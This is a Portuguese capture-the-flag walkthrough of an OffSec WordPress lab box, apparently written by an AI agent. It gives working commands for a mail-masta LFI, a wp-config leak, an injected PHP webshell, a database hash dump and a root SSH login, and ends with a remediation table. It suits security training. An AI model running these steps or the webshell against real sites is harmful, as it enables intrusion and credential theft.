---
tags: [pentest, ctf, writeup, OffSec, wordpress]
alvo: "192.168.241.50"
hostname: ""
plataforma: "OffSec"
servico: "wordpress"
cve: "CVE-2015-9115"
nivel: "Easy"
status: "rooted"
data: "2026-08-16"
atacante_ip: "192.168.45.183"
---

# Walkthrough — BTRisk (192.168.241.50)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `webshell_404.php` (webshell injetada no tema), `wp_login.sh` (script de login+injeção). Flags e hashes estão reproduzidos abaixo; não há exploit externo (tudo via curl/mysql).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 21 FTP (anon), 22 SSH, 80 HTTP (Apache), 3306 fechada externamente
  → Enum web (WordPress 3.9.14, plugin mail-masta) → LFI (CVE-2015-9115)
    → Exploração (php://filter lê wp-config.php → creds MySQL → admin:admin → webshell no tema) → shell como www-data
      → Privesc (hash MySQL do user root = MD5("roottoor"), senha reusada no root do SO) → root via SSH
```

**Resumo executivo:** a máquina ensina o encadeamento web→root clássico. O foothold vem de uma LFI num plugin desatualizado que vaza credenciais, viradas em RCE pelo editor de temas do WordPress. O privesc é por **reuso de senha**: o hash MD5 puro da conta `root` do WordPress decodifica para `roottoor`, a mesma senha do root do sistema.

---

## Como pensar neste alvo

- **Observação inicial:** robots.txt aponta `Allow: /wordpress/` — o CMS é o alvo óbvio. FTP anônimo estava aberto mas vazio (isca).
- **Restrição:** MySQL (3306) está fechado externamente — não dá para atacar o banco direto da rede. RCE tem que vir pelo próprio WordPress.
- **Pergunta ofensiva:** "WordPress 3.9.14 + plugin mail-masta têm CVE público?" → sim, LFI CVE-2015-9115.
- **Hipótese:** se a LFI lê arquivos arbitrários, dá para vazar `wp-config.php` e pegar as credenciais do banco.
- **Teste → resultado:** LFI confirmada lendo `/etc/passwd`; `php://filter` vazou o `wp-config.php` com `root:rootpassword!`.

---

## Conceitos para iniciante total

### LFI (Local File Inclusion)

- **O que é:** falha em que a aplicação inclui/lê um arquivo do servidor cujo caminho é controlado pelo usuário.
- **Por que o bug existe:** o plugin mail-masta passa o parâmetro `pl` direto para uma função de include/read sem validar o caminho.
- **Efeito prático:** ler qualquer arquivo que o usuário do webserver (www-data) tenha permissão — inclusive `/etc/passwd` e o `wp-config.php`.
- **Analogia:** é como pedir um prato do cardápio e o garçom aceitar "traz o que está no cofre da cozinha" — ele não confere se você pode pedir aquilo.

### php://filter

- **O que é:** um wrapper do PHP que aplica transformações a um fluxo antes de entregá-lo.
- **Por que é necessário:** se você inclui um `.php` cru numa LFI, o servidor **executa** o código em vez de mostrá-lo. Codificando em base64 (`convert.base64-encode`), o conteúdo vira texto inerte e você lê o fonte.
- **Efeito prático:** vazar o código-fonte de arquivos PHP (onde ficam senhas de banco, chaves, etc).

### WordPress theme editor → RCE

- **O que é:** o painel admin do WordPress permite editar arquivos `.php` do tema pelo navegador.
- **Por que vira RCE:** qualquer PHP salvo num arquivo do tema é executado quando aquele arquivo é requisitado. Injetar `system($_GET['c'])` cria uma webshell.
- **Efeito prático:** execução de comandos arbitrários como o usuário do webserver.

### Reuso de senha (credential reuse)

- **O que é:** a mesma senha usada em dois lugares diferentes.
- **Efeito prático:** quebrar a senha num contexto fraco (hash MD5 do WP) dá acesso a um contexto forte (root SSH do SO).

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.50` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | — (acesso por IP direto) |
| Ferramentas usadas | nmap, curl, whatweb, mysql (CLI via webshell), md5sum, sshpass |
| Wordlists | não necessária — crack por padrão, não por dicionário |

> ⚠️ Variáveis só aparecem aqui. No corpo abaixo, uso sempre os valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.50
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** FTP, SSH e HTTP abertos. FTP anônimo merece checagem, mas o web é o vetor mais promissor.

**Decisão tomada:** seguir para o scan detalhado nas portas 21, 22, 80 (e 3306 por precaução).

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p21,22,80,3306 -sC -sV -oN /tmp/nmap_192.168.241.50.txt 192.168.241.50
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p21,22,80,3306` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers, ftp-anon) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT     STATE  SERVICE VERSION
21/tcp   open   ftp     vsftpd 3.0.3
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp   open   ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
80/tcp   open   http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 1 disallowed entry
|_Hackers
|_http-server-header: Apache/2.4.18 (Ubuntu)
3306/tcp closed mysql
```

**O que observar:**
- `ftp-anon` → login anônimo permitido (verificar conteúdo)
- `http-robots.txt` → `Hackers` (não existia — 404) e mais tarde `Allow: /wordpress/`
- `3306 closed` → **MySQL não é atacável pela rede**, só localmente
- Apache 2.4.18 / Ubuntu 16.04 (Xenial) — stack antiga

**Decisão tomada:** FTP anônimo primeiro (custo baixo), depois foco total no WordPress.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o CMS/stack e a superfície de ataque.

**FTP anônimo (checagem rápida):**

```bash
wget -q -r "ftp://anonymous:anonymous@192.168.241.50/" -P /tmp/ftp_192.168.241.50
```

**Saída obtida:** diretório vazio — isca, sem valor.

**robots.txt:**

```bash
curl -s http://192.168.241.50/robots.txt
```

**Saída obtida:**

```
Disallow: Hackers
Allow: /wordpress/
```

**Confirmando o CMS e a versão** (arquivo público de versão do WordPress — P2 do CLAUDE.md, antes de ferox):

```bash
curl -s http://192.168.241.50/wordpress/readme.html | grep -i version
```

**Saída obtida:**

```
Version 3.9.14
```

**Decisão: rodar feroxbuster?** Não. CMS + versão já identificados (WordPress 3.9.14). Pulo direto para searchsploit. O plugin vulnerável (mail-masta) é conhecido nesta box.

**O que observar manualmente:** WordPress 3.9.14 é EOL. Plugins desatualizados são o vetor mais provável.

**Decisão tomada:** buscar CVE do WordPress/mail-masta.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** o plugin mail-masta tem vulnerabilidade conhecida?

```bash
searchsploit mail masta
```

**Saída obtida:**

```
WordPress Plugin Mail Masta 1.0 - Local File Inclusion
```

CVE-2015-9115 — LFI via parâmetro `pl` em `count_of_send.php`.

### Confirmar que o vetor existe no alvo

> P4/P5 do CLAUDE.md — provar que o endpoint vulnerável está lá antes de insistir.

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
```

**Saída obtida:**

```
root:x:0:0:root:/root:/bin/bash
btrisk:x:1000:1000:Ubuntu,,,:/home/btrisk:/bin/bash
```

**O que observar:** LFI confirmada. Usuários com shell: `root` e `btrisk`. Flag de usuário provavelmente em `/home/btrisk/`.

### Execução — LFI para vazar wp-config.php

Ler um `.php` cru faz o servidor executá-lo; uso `php://filter` para pegar o fonte em base64:

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php" \
  | grep -oE "[A-Za-z0-9+/=]{100,}" | base64 -d
```

**Explicação do argumento:** o parâmetro `pl` entra direto num `include`/`read` do PHP no plugin. O wrapper `php://filter/convert.base64-encode` transforma o conteúdo em base64 antes de ser processado, entregando o texto em vez de executá-lo.

**Saída obtida (dado bruto após decode):**

```php
define('DB_NAME', 'wordpress');
define('DB_USER', 'root');
define('DB_PASSWORD', 'rootpassword!');
define('DB_HOST', 'localhost');
$table_prefix  = 'wp_';
```

### Foothold — admin do WordPress → webshell (RCE)

Como 3306 está fechada externamente, o RCE vem pelo painel. Credenciais fracas `admin:admin` funcionam:

```bash
curl -s -c /tmp/wp_cookies.txt \
  -d "log=admin&pwd=admin&wp-submit=Log+In&testcookie=1" \
  "http://192.168.241.50/wordpress/wp-login.php"
```

Com a sessão, injeto uma webshell no `404.php` do tema `twentyfourteen` via `theme-editor.php` (o POST inclui o `_wpnonce` extraído da página do editor).

**Payload transportado ao alvo** — ⚠️ *executado no ALVO*:

```php
<?php if(isset($_GET["c"])){system($_GET["c"]);} ?>
```

**Teste do RCE:**

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/themes/twentyfourteen/404.php?c=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Decisão tomada:** shell como www-data → pegar flag de user e dumpar hashes via MySQL local.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato** (via webshell — shell não interativa, não há PTY):

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/themes/twentyfourteen/404.php?c=id;hostname"
```

**Flag de usuário:**

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/themes/twentyfourteen/404.php?c=cat%20/home/btrisk/local.txt"
```

**Saída obtida:**

```
69ab26147f5b9271ed8d61e78e795369
```

**Dump dos hashes do WordPress** (MySQL só acessível localmente, mas o webshell roda no próprio host):

```bash
curl -s "http://192.168.241.50/.../404.php?c=mysql -uroot -prootpassword! wordpress -e 'SELECT user_login,user_pass FROM wp_users;'"
```

**Saída obtida:**

```
user_login  user_pass
root        a318e4507e5a74604aafb45e4741edd3
admin       21232f297a57a5a743894a0e4a801fc3
```

**O que observar:** os hashes têm 32 hex = **MD5 puro** (não o formato `$P$` normal do WordPress). Isso é uma pista de que foram inseridos manualmente e podem seguir um padrão simples.

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é `sudo -l` — mas aqui a shell é não-interativa (www-data sem senha), então o caminho mais rápido é quebrar o hash.

**Análise dos hashes:**
- `21232f297a57a5a743894a0e4a801fc3` = MD5 conhecido de `admin`
- `a318e4507e5a74604aafb45e4741edd3` = não cai na rockyou

O crack vem de reconhecer o **padrão** `usuário + senha-default`. Para a conta `root`, testo `root`+`toor`:

```bash
echo -n "roottoor" | md5sum
```

**Saída obtida:**

```
a318e4507e5a74604aafb45e4741edd3  -
```

**Bate!** A senha é `roottoor`. Testo o **reuso na conta root do sistema** via SSH:

```bash
sshpass -p "roottoor" ssh -o StrictHostKeyChecking=no root@192.168.241.50 "id; hostname; cat /root/proof.txt"
```

**Saída obtida (id mostrando uid=0):**

```
uid=0(root) gid=0(root) groups=0(root)
ubuntu
f8c7efbae887b64137ecf6d7c7c24eae
```

**Vetor de privesc identificado:** reuso de credencial — senha do hash MD5 do WordPress (`roottoor`) reutilizada como senha do root do SO.

**Flag de root:**

```
f8c7efbae887b64137ecf6d7c7c24eae
```

---

## Alternativa visual com Burp Suite

> Preencher quando houve HTTP/API interceptável.

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar o POST de login em `/wordpress/wp-login.php`
3. Enviar para Repeater (Ctrl+R)
4. Também é possível interceptar a LFI: enviar `count_of_send.php?pl=...` para o Repeater e trocar o caminho do arquivo alvo iterativamente
5. Indicador de sucesso: resposta contendo o conteúdo de `/etc/passwd` ou o base64 do wp-config

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s "http://192.168.241.50/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Ler `wp-config.php` cru na LFI não retornava nada | O servidor executa o PHP em vez de exibi-lo | Usar `php://filter/convert.base64-encode` para vazar o fonte |
| RCE via MySQL (UDF `sys_exec` / `LOAD_FILE`) falhou | 3306 fechada externamente e `secure_file_priv` restringia; `LOAD_FILE` retornava NULL | Trocar para webshell via theme editor |
| Hash de root não caía na rockyou | Senha `roottoor` é concatenação de padrões, não palavra de dicionário | Reconhecer o padrão `user`+`toor` e testar `md5sum` manualmente |
| `/etc/shadow` e `/var/backups/shadow.bak` ilegíveis como www-data | Permissões restritas a root | Desnecessário — hash veio do banco WordPress |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| LFI mail-masta (CVE-2015-9115) | Parâmetro `pl` concatenado direto num include sem validação | Atualizar/remover o plugin; validar/whitelistar caminhos |
| Credenciais fracas (`admin:admin`, `rootpassword!`) | Senhas default nunca trocadas | Impor senhas fortes; remover contas default |
| Theme editor → RCE | Edição de PHP pelo painel habilitada | `define('DISALLOW_FILE_EDIT', true);` no wp-config |
| Reuso de senha WP↔root | Mesma senha em contextos de risco diferente | Senhas únicas por serviço; `PermitRootLogin no` no SSH |

---

## Glossário

- **LFI** — Local File Inclusion; ler/incluir arquivos arbitrários do servidor via entrada controlada.
- **php://filter** — wrapper do PHP que transforma um fluxo (ex: base64) antes de processá-lo; usado para vazar fonte PHP.
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **MD5 puro** — hash MD5 sem salt; rápido de quebrar e vulnerável a rainbow tables/padrões.
- **Credential reuse** — reutilização da mesma senha em serviços distintos.
- **Webshell** — script (aqui PHP) plantado no alvo que executa comandos recebidos via HTTP.
- **secure_file_priv** — variável do MySQL que restringe onde `LOAD_FILE`/`INTO OUTFILE` podem operar.
- **GTFOBins** — catálogo de binários Unix abusáveis (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb/readme antes de qualquer ferox
- [x] Arquivo de versão do CMS checado antes de ferox (readme.html → 3.9.14)
- [x] Vetor confirmado no alvo (curl lendo /etc/passwd) antes de insistir
- [x] Nomes reais dos campos de login inspecionados (log/pwd)
- [~] `sudo -l` — shell não-interativa; crack de hash foi o caminho mais rápido
- [x] Hashes dumpados e analisados por padrão, não só rockyou
- [x] Flags localizadas e conteúdo lido
- [x] Artefatos (webshell) documentados
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (21,22,80) → nmap versões (vsftpd 3.0.3, OpenSSH 7.2, Apache 2.4.18, 3306 fechada)
  → robots.txt + readme.html → WordPress 3.9.14 + plugin mail-masta
    → searchsploit → LFI CVE-2015-9115
      → confirmar vetor (curl /etc/passwd) → php://filter vaza wp-config.php (root:rootpassword!)
        → admin:admin → theme editor → webshell 404.php → shell como www-data
          → cat local.txt (user flag) → dump wp_users (MySQL local)
            → MD5("roottoor") = hash root → reuso de senha → SSH root → proof.txt
```

**Flags:**
- **User:** `69ab26147f5b9271ed8d61e78e795369`
- **Root:** `f8c7efbae887b64137ecf6d7c7c24eae`

---

*Write-up produzido em ambiente controlado e autorizado para fins educacionais.*
